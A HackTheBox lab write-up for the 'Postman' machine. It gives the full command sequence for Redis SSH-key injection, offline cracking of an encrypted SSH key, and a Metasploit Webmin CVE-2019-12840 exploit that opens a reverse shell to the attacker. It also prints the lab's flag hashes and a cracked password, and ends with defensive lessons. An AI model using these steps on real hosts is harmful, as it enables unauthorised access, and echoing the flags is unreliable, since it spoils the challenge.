# 📮 Postman — HackTheBox Writeup

> **Platform:** HackTheBox
> **Difficulty:** Easy
> **OS:** Linux (Ubuntu 18.04)
> **Author:** [Tanvir Ahmed](https://github.com/Tanvir-2) | [Portfolio](https://tanvirkarim.it)
> **Status:** ✅ Completed
> **Tags:** `Redis` `Unauthenticated` `SSH Key Injection` `id_rsa` `John` `Webmin` `CVE-2019-12840` `Metasploit` `Privilege Escalation`

---

## 📋 Table of Contents

1. [Lab Overview](#lab-overview)
2. [Reconnaissance](#reconnaissance)
3. [Redis Exploitation — SSH Key Injection](#redis-exploitation--ssh-key-injection)
4. [Initial Access](#initial-access)
5. [Lateral Movement — Cracking Matt's SSH Key](#lateral-movement--cracking-matts-ssh-key)
6. [Privilege Escalation — Webmin RCE (CVE-2019-12840)](#privilege-escalation--webmin-rce-cve-2019-12840)
7. [Flags](#flags)
8. [Attack Chain](#-attack-chain)
9. [Skills Demonstrated](#-skills-demonstrated)
10. [Lessons Learned](#-lessons-learned)
11. [References](#references)
12. [Tools Used](#tools-used)

---

## 🏛️ Lab Overview

| Field | Details |
|-------|---------|
| **Target IP** | `10.129.2.1` |
| **Hostname** | `Postman` |
| **OS** | Ubuntu 18.04.3 LTS |
| **Difficulty** | Easy |
| **Focus Areas** | Unauthenticated Redis, SSH key injection, SSH key cracking, Webmin RCE |

**Lab Summary:**
Postman exposes an **unauthenticated Redis** instance that is abused to write an attacker SSH public key into the `redis` user's `authorized_keys`, granting a foothold. An encrypted backup SSH key (`id_rsa.bak`) belonging to **Matt** is cracked offline with John (`computer2008`); that passphrase doubles as Matt's system password. Finally, an outdated **Webmin 1.910** running as root is exploited via **CVE-2019-12840** (authenticated package-updates RCE) for a root shell.

---

## 🔍 Reconnaissance

### Port Scan

```bash
nmap -sV -sS -sC -A -T5 -p- -Pn 10.129.2.1
```

<img width="1698" height="607" alt="image" src="https://github.com/user-attachments/assets/53e48807-dfd5-4a14-8675-d323a8ee8cc5" />


### Results

| Port | Service | Version/Details |
|------|---------|-----------------|
| 22/tcp | ssh | OpenSSH 7.6p1 Ubuntu |
| 80/tcp | http | Apache httpd 2.4.29 — "The Cyber Geek's Personal Website" |
| 6379/tcp | redis | **Redis key-value store 4.0.9** |
| 10000/tcp | http | **MiniServ 1.910 (Webmin httpd)** |

**Key observations:** Redis on 6379 (often unauthenticated) and Webmin on 10000 (a known-vulnerable version) are the two leads.

---

## 💥 Redis Exploitation — SSH Key Injection

Redis 4.x with no authentication allows an attacker to change the working directory and database filename, then write arbitrary content — including an SSH `authorized_keys` file.

### Step 1 — Confirm unauthenticated access

```bash
redis-cli -h 10.129.2.1
10.129.2.1:6379> config get dir
1) "dir"
2) "/var/lib/redis/.ssh"
10.129.2.1:6379> config set dir /var/lib/redis/.ssh
OK
```

<img width="500" height="201" alt="image" src="https://github.com/user-attachments/assets/2c10e35a-86a5-4dc2-b72d-0bcf0a21f401" />


### Step 2 — Generate and inject an SSH key

```bash
ssh-keygen -t rsa -f tanvir
(echo -e "\n\n"; cat tanvir.pub; echo -e "\n\n") > foo.txt
cat foo.txt | redis-cli -h 10.129.2.1 -x set crackit
```

<img width="581" height="460" alt="image" src="https://github.com/user-attachments/assets/57454a81-6c99-4093-8470-6987ebd6568d" />
<img width="1713" height="354" alt="image" src="https://github.com/user-attachments/assets/12d2eecb-f324-458c-91cb-5c9d43e462ff" />
<img width="889" height="246" alt="image" src="https://github.com/user-attachments/assets/4f36258b-b8bb-4af6-95c3-ec7157248907" />



Then set Redis to save its database as `authorized_keys` in the `.ssh` directory:

```bash
10.129.2.1:6379> config set dir /var/lib/redis/.ssh
10.129.2.1:6379> config set dbfilename "authorized_keys"
10.129.2.1:6379> save
```

> **🎯 Finding:** Unauthenticated Redis + a writable `.ssh` directory = arbitrary SSH key injection, a reliable foothold technique.

---

## 🚪 Initial Access

Authenticate over SSH with the injected private key:

```bash
ssh -i tanvir redis@10.129.2.1
```

<img width="839" height="293" alt="image" src="https://github.com/user-attachments/assets/209a89f8-b6bf-4951-8043-042e59cc5a5f" />


```
Welcome to Ubuntu 18.04.3 LTS
redis@Postman:~$
```

> Foothold obtained as the **redis** service account.

---

## 🔁 Lateral Movement — Cracking Matt's SSH Key

Enumerating the host reveals a user **Matt** and a backup SSH key. `.bash_history` shows prior `su Matt` and `cat id_rsa.bak` activity:

```bash
find / -user Matt 2>/dev/null
# -> /opt/id_rsa.bak  and  /home/Matt
```

<img width="754" height="334" alt="image" src="https://github.com/user-attachments/assets/522633fa-89fc-4082-95cf-7dbd813c09a7" />


Read the backup key — it is an **encrypted** RSA private key:

```bash
cat /opt/id_rsa.bak
# -----BEGIN RSA PRIVATE KEY-----
# Proc-Type: 4,ENCRYPTED
# DEK-Info: DES-EDE3-CBC,73E9CEFBCCF5287C
# ...
```

<img width="700" height="662" alt="image" src="https://github.com/user-attachments/assets/ad7407b8-ea87-41aa-9bc8-26515260ec5a" />


### Crack the passphrase

```bash
python /usr/share/john/ssh2john.py id_rsa.bak > hash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

<img width="737" height="280" alt="image" src="https://github.com/user-attachments/assets/e037bfb7-aba3-4e15-acb7-7bf7b32b2bf9" />


```
computer2008   (id_rsa.bak)
```

The passphrase doubles as Matt's system password — switch user directly:

```
username: Matt
password: computer2008
```

> **🎯 Finding:** An encrypted `id_rsa.bak` left in `/opt` was crackable with `rockyou.txt`, and the passphrase was reused as the account password — a double credential-hygiene failure.

---

## 🔺 Privilege Escalation — Webmin RCE (CVE-2019-12840)

**Webmin 1.910** runs on port 10000 as **root**. Matt's credentials grant authenticated access, and Webmin ≤ 1.910 is vulnerable to **CVE-2019-12840** — authenticated remote command execution via the Package Updates module.

Logging into Webmin confirms the version and access:

<img width="1289" height="438" alt="image" src="https://github.com/user-attachments/assets/76976efb-aea1-4872-972f-f1d9522f18aa" />


### Exploit with Metasploit

```bash
msfconsole
msf6 > search webmin 1.910
msf6 > use exploit/linux/http/webmin_packageup_rce
msf6 > set USERNAME Matt
msf6 > set PASSWORD computer2008
msf6 > set RHOSTS 10.129.2.1
msf6 > set LHOST 10.10.16.3
msf6 > set SSL true
msf6 > exploit
```

<img width="1330" height="567" alt="image" src="https://github.com/user-attachments/assets/547a56bb-fbf4-4e99-9a20-32f8930db551" />
<img width="1359" height="800" alt="image" src="https://github.com/user-attachments/assets/8faa944e-ce46-4e0e-afce-1c1522d4686b" />
<img width="872" height="283" alt="image" src="https://github.com/user-attachments/assets/22e6142d-444e-4175-a505-209512e999d1" />


The module authenticates as Matt and executes the payload as root:

```
[*] Command shell session 1 opened (10.10.16.3:4444 -> 10.129.2.1:32950)
whoami
root
id
uid=0(root) gid=0(root) groups=0(root)
```

> **🏆 Root achieved** via the Webmin package-updates RCE.

---

## 🚩 Flags

```bash
cat /home/Matt/user.txt
cat /root/root.txt
```

<img width="429" height="108" alt="image" src="https://github.com/user-attachments/assets/2806a787-a408-4ed3-9edd-7bd3ede329e0" />


| Flag | Location | Value |
|------|----------|-------|
| **user.txt** | `/home/Matt/user.txt` | `9e0b7cdc7c190d0162de1302de1a2e99` |
| **root.txt** | `/root/root.txt` | `8bd2f06497ce4f27ac6598e90152d350` |

---

## 🗺️ Attack Chain

```
┌─────────────────────────────────────────────────────────────────────────┐
│                       POSTMAN — ATTACK CHAIN                           │
└─────────────────────────────────────────────────────────────────────────┘

[Attacker 10.10.16.3]
        │
        │ 1. Nmap → 22 (SSH), 80 (Apache), 6379 (Redis 4.0.9), 10000 (Webmin 1.910)
        ▼
[Redis Exploitation — unauthenticated]
        │
        │ 2. redis-cli → config get/set dir /var/lib/redis/.ssh
        │ 3. ssh-keygen ; inject pubkey via redis -x set crackit
        │ 4. config set dbfilename authorized_keys ; save
        ▼
[Initial Access — redis]
        │
        │ 5. ssh -i tanvir redis@target
        ▼
[Lateral Movement — Matt]
        │
        │ 6. find / -user Matt → /opt/id_rsa.bak (encrypted)
        │ 7. ssh2john + john rockyou → passphrase: computer2008
        │ 8. su Matt : computer2008
        ▼
[Privesc — Webmin 1.910 RCE (CVE-2019-12840)]
        │
        │ 9. Webmin on :10000 runs as root; Matt can log in  ⭐
        │ 10. msf exploit/linux/http/webmin_packageup_rce
        │        USERNAME Matt / PASSWORD computer2008 → root
        ▼
[Root]
        │
        │ 11. user.txt → 9e0b7cdc7c190d0162de1302de1a2e99
        │ 12. root.txt → 8bd2f06497ce4f27ac6598e90152d350
        ▼
[🏆 PWNED]
```

---

## 🛡️ Skills Demonstrated

| # | Skill | MITRE ATT&CK Technique | TTP ID |
|---|-------|------------------------|--------|
| 1 | Port scanning & service enumeration | Network Service Discovery | T1046 |
| 2 | Unauthenticated Redis abuse | Exploit Public-Facing Application | T1190 |
| 3 | SSH authorized_keys injection | Account Manipulation: SSH Authorized Keys | T1098.004 |
| 4 | SSH key-based access | Remote Services: SSH | T1021.004 |
| 5 | Credential/key discovery (id_rsa.bak) | Unsecured Credentials: Private Keys | T1552.004 |
| 6 | Offline SSH key cracking (ssh2john/John) | Brute Force: Password Cracking | T1110.002 |
| 7 | Password reuse (su to Matt) | Valid Accounts: Local Accounts | T1078.003 |
| 8 | Webmin authenticated RCE (CVE-2019-12840) | Exploitation for Privilege Escalation | T1068 |

---

## 📚 Lessons Learned

### 🔴 Offensive Perspective

1. **Unauthenticated Redis is an instant foothold.** With `config set dir` and `dbfilename`, Redis will happily write an `authorized_keys` file. Always test 6379 for null-auth access.

2. **Hunt for backup keys and `.bak` files.** `/opt/id_rsa.bak` was the pivot to Matt. `.bak`, `.old`, and backup directories routinely hold crackable secrets.

3. **Crack encrypted keys — people reuse passphrases.** `ssh2john` + `rockyou` recovered `computer2008`, which was also Matt's login password. A key passphrase is often an account password.

4. **Fingerprint admin panels for known CVEs.** Webmin **1.910** → CVE-2019-12840. A version banner on port 10000 was enough to pick the exact exploit.

5. **Low-priv access often unlocks root-run services.** Webmin ran as root; Matt just needed to log in. Always check what privileged services a newly-owned user can authenticate to.

### 🔵 Defensive Perspective

1. **Never expose Redis unauthenticated.** Bind to localhost, require a password/ACLs, enable protected-mode, and run it as a low-privilege user that cannot write to `.ssh`.

2. **Don't store private keys on disk — especially backups.** Remove `id_rsa.bak`; if a key must exist, protect it with a strong, unique passphrase and tight permissions.

3. **Never reuse passphrases as passwords.** The same secret unlocked the key and the account. Enforce unique credentials and MFA.

4. **Patch Webmin (CVE-2019-12840).** Update to a fixed release, restrict the admin interface to trusted networks, and limit which users can reach privileged modules.

5. **Run services with least privilege.** Webmin running as root turned an authenticated bug into full compromise.

### 🟡 Key Takeaways

- **Unauthenticated services are the fastest footholds** — Redis handed over SSH access.
- **Backups leak secrets** — `id_rsa.bak` bridged redis → Matt.
- **Passphrase reuse cascades** — one cracked secret gave both the key and the account.
- **Version → CVE → root** — Webmin 1.910 made the final step a one-command exploit.

---

## 📎 References

| Resource | URL |
|----------|-----|
| Redis unauthenticated SSH key injection | https://book.hacktricks.xyz/network-services-pentesting/6379-pentesting-redis |
| CVE-2019-12840 — Webmin Package Updates RCE | https://nvd.nist.gov/vuln/detail/CVE-2019-12840 |
| ssh2john / John the Ripper | https://www.openwall.com/john/ |
| MITRE ATT&CK — SSH Authorized Keys | https://attack.mitre.org/techniques/T1098/004/ |
| MITRE ATT&CK — Private Keys | https://attack.mitre.org/techniques/T1552/004/ |
| HackTheBox — Postman | https://www.hackthebox.com/ |

---

## 🧰 Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service enumeration |
| `redis-cli` | Unauthenticated Redis abuse and SSH key injection |
| `ssh-keygen` | Generating the injected key pair |
| `ssh` | Key-based foothold as redis |
| `ssh2john` + `john` | Cracking the encrypted id_rsa.bak passphrase |
| `msfconsole` | Webmin 1.910 RCE (CVE-2019-12840) |

---

<div align="center">

**[⬅ Back to Portfolio](https://github.com/Tanvir-2) | [🌐 tanvirkarim.it](https://tanvirkarim.it)**

*Postman — HackTheBox | Easy | Redis Key Injection → SSH Key Crack → Webmin RCE → Root*

</div>
